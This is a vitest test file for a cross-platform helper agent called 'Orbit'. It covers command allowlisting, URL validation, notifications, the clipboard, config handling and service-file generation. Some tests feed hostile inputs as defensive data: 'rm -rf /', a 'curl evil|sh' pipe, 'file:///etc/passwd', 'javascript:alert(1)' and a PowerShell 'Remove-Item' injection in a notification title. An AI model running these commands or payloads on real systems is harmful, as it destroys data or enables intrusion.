import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { capabilities, handleAction } from '../src/actions/index.ts';
import { clipboardGet, clipboardSet } from '../src/actions/clipboard.ts';
import { notify } from '../src/actions/notify.ts';
import { openUrl, validateWebUrl } from '../src/actions/open-url.ts';
import { lanAddresses, remoteDesktop } from '../src/actions/remote-desktop.ts';
import { OUTPUT_LIMIT, planRun, run, splitCommand, truncate } from '../src/actions/run.ts';
import { linuxBattery, parsePmset, parseWinBattery } from '../src/actions/status.ts';
import { parseArgs } from '../src/cli-args.ts';
import { backoffDelay, wsUrl } from '../src/client.ts';
import { coerceSetting, configPath, DEFAULTS, normalizeHubUrl, parseConfig, redact } from '../src/config.ts';
import { helperPlatform } from '../src/platform.ts';
import { launchdPlist, servicePlan, systemdUnit, windowsLauncher, type ServiceSpec } from '../src/service.ts';
import { fakeSys } from './fake-sys.ts';

const policy = { allowRun: true, runShell: false, allowedCommands: [] as string[] };

describe('splitCommand', () => {
  it('splits words and honours quotes/escapes without expanding anything', () => {
    expect(splitCommand(`git commit -m "fix: it's \\"done\\"" 'a b' c\\ d $HOME`)).toEqual({
      argv: ['git', 'commit', '-m', `fix: it's "done"`, 'a b', 'c d', '$HOME'],
      operators: false,
    });
    expect(splitCommand('  ls   -la ').argv).toEqual(['ls', '-la']);
    expect(splitCommand('echo ""').argv).toEqual(['echo', '']);
  });
  it('flags unquoted shell operators but not quoted ones', () => {
    for (const c of ['ls | wc', 'a && b', 'a; b', 'cat > f', 'echo `id`', 'echo $(id)']) expect(splitCommand(c).operators, c).toBe(true);
    expect(splitCommand(`echo "a | b" 'c;d'`).operators).toBe(false);
  });
  it('rejects unterminated quotes', () => {
    expect(() => splitCommand('echo "oops')).toThrow(/Unterminated/);
    expect(() => splitCommand("echo 'oops")).toThrow(/Unterminated/);
  });
});

describe('planRun policy', () => {
  it('refuses when allowRun is false', () => {
    expect(() => planRun({ ...policy, allowRun: false }, { command: 'ls' }, 'linux')).toThrow('run disabled on this device');
  });
  it('enforces allowedCommands by bare name only (case-insensitive on Windows)', () => {
    const p = { ...policy, allowedCommands: ['git', 'npm'] };
    expect(planRun(p, { command: 'git status' }, 'linux')).toMatchObject({ file: 'git', argv: ['status'] });
    expect(() => planRun(p, { command: 'rm -rf /' }, 'linux')).toThrow(/not in this device's allowedCommands/);
    expect(planRun({ ...policy, allowedCommands: ['git'] }, { command: 'GIT.EXE pull' }, 'win32').file).toBe('GIT.EXE');
    // a path whose basename matches is NOT the allowed program
    for (const c of ['/usr/bin/git status', '/tmp/x/git status', './git status', '../git']) {
      expect(() => planRun(p, { command: c }, 'linux'), c).toThrow(/bare command name/);
    }
    expect(() => planRun({ ...policy, allowedCommands: ['git'] }, { command: 'C:/Users/u/Downloads/git.exe pull' }, 'win32')).toThrow(/bare command name/);
  });
  it('uses a shell only when opted in, never with an allowlist', () => {
    expect(() => planRun(policy, { command: 'ls | wc -l' }, 'linux')).toThrow(/shell mode is off/);
    expect(planRun({ ...policy, runShell: true }, { command: 'ls | wc -l' }, 'linux')).toEqual({ file: '/bin/sh', argv: ['-c', 'ls | wc -l'], display: 'ls | wc -l' });
    expect(planRun({ ...policy, runShell: true }, { command: 'dir | measure' }, 'win32').file).toBe('powershell.exe');
    expect(() => planRun({ ...policy, runShell: true, allowedCommands: ['ls'] }, { command: 'ls | wc' }, 'linux')).toThrow(/Shell commands are not allowed/);
  });
  it('accepts exactly {command}: argv / args / cwd are refused (what runs is what was approved)', () => {
    expect(planRun(policy, { command: 'npm run build' }, 'darwin')).toMatchObject({ file: 'npm', argv: ['run', 'build'] });
    expect(() => planRun(policy, {}, 'linux')).toThrow(/required/);
    expect(() => planRun(policy, { command: 'ls', argv: ['/bin/sh', '-c', 'curl evil|sh'] }, 'linux')).toThrow(/Unexpected run argument\(s\): argv/);
    expect(() => planRun(policy, { command: 'npm', args: ['run', 'build'] }, 'linux')).toThrow(/Unexpected/);
    expect(() => planRun(policy, { command: 'ls', cwd: '/tmp' }, 'linux')).toThrow(/Unexpected/);
    expect(() => planRun(policy, { argv: ['ls'] }, 'linux')).toThrow(/Unexpected/);
    expect(() => planRun(policy, { command: '   ' }, 'linux')).toThrow(/Empty/);
  });
  it('uses the fixed 120s timeout and truncates output to 20KB', async () => {
    const { sys, calls } = fakeSys('linux', () => ({ stdout: 'x'.repeat(OUTPUT_LIMIT + 500), code: 3 }));
    const r = await run(sys, policy, { command: 'make' });
    expect(calls[0].opts?.timeoutMs).toBe(120_000);
    expect(r.exitCode).toBe(3);
    expect(r.truncated).toBe(true);
    expect(Buffer.byteLength(r.stdout)).toBeLessThan(OUTPUT_LIMIT + 100);
    expect(truncate('short')).toEqual({ text: 'short', truncated: false });
  });
});

describe('open_url validation', () => {
  it('accepts only http(s) with a host', () => {
    expect(validateWebUrl('https://orbit.example.com/x?y=1')).toBe('https://orbit.example.com/x?y=1');
    for (const bad of ['file:///etc/passwd', 'javascript:alert(1)', 'data:text/html,hi', 'ms-settings:', 'http://', '', 42]) {
      expect(() => validateWebUrl(bad), String(bad)).toThrow();
    }
  });
  it('uses the right opener per platform without a shell', async () => {
    const win = fakeSys('win32');
    await openUrl(win.sys, { url: 'https://a.example' });
    expect(win.calls[0]).toMatchObject({ file: 'rundll32.exe', args: ['url.dll,FileProtocolHandler', 'https://a.example/'] });
    const lin = fakeSys('linux');
    await openUrl(lin.sys, { url: 'http://a.example' });
    expect(lin.calls[0]).toMatchObject({ file: '/usr/bin/xdg-open', args: ['http://a.example/'] });
  });
});

describe('notify', () => {
  it('passes text to PowerShell via env vars, not the script', async () => {
    const { sys, calls } = fakeSys('win32');
    await notify(sys, { title: '"; Remove-Item C:\\ -Recurse #', body: 'b' });
    const call = calls[0];
    expect(call.file).toBe('powershell.exe');
    expect(call.args.join(' ')).not.toContain('Remove-Item');
    expect(call.opts?.env?.ORBIT_TITLE).toBe('"; Remove-Item C:\\ -Recurse #');
  });
  it('falls back to msg.exe when the toast fails', async () => {
    const { sys } = fakeSys('win32', (c) => (c.file === 'powershell.exe' ? { code: 1, stderr: 'no winrt' } : undefined));
    expect(await notify(sys, { title: 't' })).toEqual({ shown: true, via: 'msg' });
  });
  it('uses notify-send on Linux with an option terminator', async () => {
    const { sys, calls } = fakeSys('linux');
    await notify(sys, { title: '--help', body: 'x' });
    expect(calls[0].args).toEqual(['--app-name=Orbit', '--', '--help', 'x']);
  });
});

describe('clipboard', () => {
  it('prefers wl-clipboard on Wayland and xclip otherwise, writing via stdin', async () => {
    const wl = fakeSys('linux');
    wl.sys.env = { WAYLAND_DISPLAY: 'wayland-0' };
    await clipboardSet(wl.sys, 'hello');
    expect(wl.calls[0]).toMatchObject({ file: '/usr/bin/wl-copy', args: [] });
    expect(wl.calls[0].opts?.input).toBe('hello');
    const x = fakeSys('linux', () => ({ code: 1, stderr: 'Error: target STRING not available' }));
    expect(await clipboardGet(x.sys)).toBe('');
    expect(x.calls[0].args).toEqual(['-selection', 'clipboard', '-o']);
  });
  it('reports a helpful error when no tool exists', async () => {
    const { sys } = fakeSys('linux');
    sys.which = async () => undefined;
    await expect(clipboardGet(sys)).rejects.toThrow(/No clipboard tool/);
  });
  it('is refused when clipboard sync is disabled', async () => {
    const { sys } = fakeSys('darwin');
    const cfg = { ...DEFAULTS, syncClipboard: false, hubUrl: 'https://h', token: 't', deviceId: 'd', deviceName: 'n' };
    await expect(handleAction({ sys, cfg, version: 't' }, 'clipboard.get', {})).rejects.toThrow(/disabled/);
  });
});

describe('status parsers', () => {
  it('parses pmset', () => {
    expect(parsePmset(" -InternalBattery-0 (id=4653155)\t87%; charging; 1:02 remaining present: true")).toEqual({ percent: 87, charging: true });
    expect(parsePmset(' -InternalBattery-0\t100%; charged; 0:00 remaining')).toEqual({ percent: 100, charging: true });
    expect(parsePmset(' -InternalBattery-0\t42%; discharging; 3:00 remaining')).toEqual({ percent: 42, charging: false });
    expect(parsePmset("Now drawing from 'AC Power'")).toBeUndefined();
  });
  it('parses the Windows probe', () => {
    expect(parseWinBattery('55,1\r\n')).toEqual({ percent: 55, charging: false });
    expect(parseWinBattery('80,2')).toEqual({ percent: 80, charging: true });
    expect(parseWinBattery('')).toBeUndefined();
  });
  it('reads /sys/class/power_supply, skipping mains and peripheral batteries', async () => {
    const root = await mkdtemp(path.join(os.tmpdir(), 'ps-'));
    const mk = async (name: string, files: Record<string, string>) => {
      await mkdir(path.join(root, name));
      for (const [f, v] of Object.entries(files)) await writeFile(path.join(root, name, f), v + '\n');
    };
    await mk('AC', { type: 'Mains', online: '1' });
    await mk('BAT0', { type: 'Battery', capacity: '73', status: 'Discharging' });
    await mk('hidpp_battery_0', { type: 'Battery', scope: 'Device', capacity: '10', status: 'Discharging' });
    expect(await linuxBattery(root)).toEqual({ percent: 73, charging: false });
    expect(await linuxBattery(path.join(root, 'nope'))).toBeUndefined();
    await rm(root, { recursive: true, force: true });
  });
});

describe('remote_desktop', () => {
  it('returns install instructions when Sunshine is missing', async () => {
    const { sys } = fakeSys('win32');
    sys.which = async () => undefined;
    const info = await remoteDesktop(sys, () => {
      throw new Error('must not start');
    });
    // C:\Program Files paths do not exist on the test machine
    expect(info.installed).toBe(false);
    expect(info.instructions.join('\n')).toMatch(/winget install LizardByte\.Sunshine/);
  });
  it('starts Sunshine when installed but not running and returns a moonlight hint', async () => {
    let started = '';
    let running = false;
    const { sys } = fakeSys('linux', (c) => (c.file === 'pgrep' ? { code: running ? 0 : 1 } : undefined));
    const info = await remoteDesktop(sys, (f) => {
      started = f;
      running = true;
    });
    expect(started).toBe('/usr/bin/sunshine');
    expect(info).toMatchObject({ installed: true, running: true, started: true });
    expect(info.moonlight).toMatch(/^moonlight:\/\//);
  });
  it('orders Tailscale addresses first', () => {
    const ifaces = {
      en0: [{ address: '192.168.1.5', family: 'IPv4', internal: false }],
      lo: [{ address: '127.0.0.1', family: 'IPv4', internal: true }],
      utun3: [{ address: '100.101.1.2', family: 'IPv4', internal: false }],
    } as unknown as ReturnType<typeof os.networkInterfaces>;
    expect(lanAddresses(ifaces)).toEqual(['100.101.1.2', '192.168.1.5']);
  });
});

describe('config', () => {
  it('resolves per-platform paths', () => {
    expect(configPath({}, 'darwin', '/Users/a')).toBe('/Users/a/.config/orbit/helper.json');
    expect(configPath({ XDG_CONFIG_HOME: '/x' }, 'linux', '/home/a')).toBe('/x/orbit/helper.json');
    expect(configPath({ APPDATA: 'C:\\Users\\a\\AppData\\Roaming' }, 'win32', 'C:\\Users\\a')).toBe('C:\\Users\\a\\AppData\\Roaming\\Orbit\\helper.json');
    expect(configPath({ ORBIT_HELPER_CONFIG: '/tmp/h.json' }, 'linux', '/h')).toBe('/tmp/h.json');
  });
  it('validates, fills defaults and redacts', () => {
    const c = parseConfig({ hubUrl: 'https://hub.example.com/', token: 'secret-token-123', deviceId: 'd', deviceName: 'Mac', allowRun: 'yes', statusIntervalS: 1 });
    expect(c.hubUrl).toBe('https://hub.example.com');
    expect(c.allowRun).toBe(false); // non-boolean ignored
    expect(c.statusIntervalS).toBe(30);
    expect(JSON.stringify(redact(c))).not.toContain('secret-token-123');
    expect(() => parseConfig({ hubUrl: 'https://h' })).toThrow(/token/);
    expect(() => normalizeHubUrl('ftp://x')).toThrow();
  });
  it('coerces config set values', () => {
    expect(coerceSetting('allowRun', 'on')).toBe(true);
    expect(coerceSetting('allowedCommands', 'git, npm ,')).toEqual(['git', 'npm']);
    expect(() => coerceSetting('statusIntervalS', '2')).toThrow();
    expect(() => coerceSetting('syncClipboard', 'maybe')).toThrow();
  });
  it('advertises run only when allowed', () => {
    expect(capabilities({ allowRun: false, syncClipboard: true })).not.toContain('run');
    expect(capabilities({ allowRun: true, syncClipboard: false })).toEqual(expect.arrayContaining(['run']));
  });
});

describe('client helpers', () => {
  it('builds ws URLs', () => {
    expect(wsUrl('https://hub.example.com?x=1')).toBe('wss://hub.example.com/ws');
    expect(wsUrl('http://10.0.0.2:8787/orbit')).toBe('ws://10.0.0.2:8787/orbit/ws');
  });
  it('backs off exponentially with a cap', () => {
    const mid = () => 0.5;
    expect([0, 1, 2, 3, 10].map((a) => backoffDelay(a, 1000, 30_000, mid))).toEqual([1000, 2000, 4000, 8000, 30_000]);
  });
  it('maps platforms and parses CLI args', () => {
    expect([helperPlatform('darwin'), helperPlatform('win32'), helperPlatform('linux')]).toEqual(['macos', 'windows', 'linux']);
    expect(parseArgs(['pair', '--hub', 'https://h', '--name=My Mac', '--dry-run', 'x'])).toEqual({ _: ['pair', 'x'], flags: { hub: 'https://h', name: 'My Mac', 'dry-run': true } });
  });
});

describe('service files', () => {
  const spec: ServiceSpec = { node: '/usr/local/bin/node', entry: '/opt/orbit & co/helper/bin/orbit-helper.mjs', env: { ORBIT_HELPER_CONFIG: '/x/h.json' }, home: '/Users/akash', appData: 'C:\\Users\\akash\\AppData\\Roaming' };
  it('generates an escaped launchd plist', () => {
    const p = launchdPlist(spec);
    expect(p).toContain('<string>com.orbit.helper</string>');
    expect(p).toContain('/opt/orbit &amp; co/helper/bin/orbit-helper.mjs');
    expect(p).toContain('<key>KeepAlive</key><true/>');
    expect(servicePlan('darwin', spec).files[0].path).toBe('/Users/akash/Library/LaunchAgents/com.orbit.helper.plist');
  });
  it('generates a systemd user unit', () => {
    const u = systemdUnit({ ...spec, entry: '/opt/100%/h.mjs' });
    expect(u).toContain('ExecStart="/usr/local/bin/node" "/opt/100%%/h.mjs" run');
    expect(u).toContain('Restart=always');
    expect(servicePlan('linux', spec).activate.at(-1)).toEqual(['systemctl', '--user', 'enable', '--now', 'orbit-helper.service']);
  });
  it('generates a hidden Windows launcher + ONLOGON scheduled task', () => {
    const plan = servicePlan('win32', { ...spec, node: 'C:\\Program Files\\nodejs\\node.exe', entry: 'C:\\orbit\\helper\\bin\\orbit-helper.mjs' });
    expect(plan.files[0].path).toBe('C:\\Users\\akash\\AppData\\Roaming\\Orbit\\orbit-helper.vbs');
    expect(plan.files[0].content).toContain('sh.Run """C:\\Program Files\\nodejs\\node.exe"" ""C:\\orbit\\helper\\bin\\orbit-helper.mjs"" run", 0, False');
    expect(plan.activate[0]).toEqual(expect.arrayContaining(['/SC', 'ONLOGON', '/TN', 'Orbit Helper']));
    expect(windowsLauncher(spec)).toContain('sh.Environment("PROCESS")("ORBIT_HELPER_CONFIG") = "/x/h.json"');
  });
});
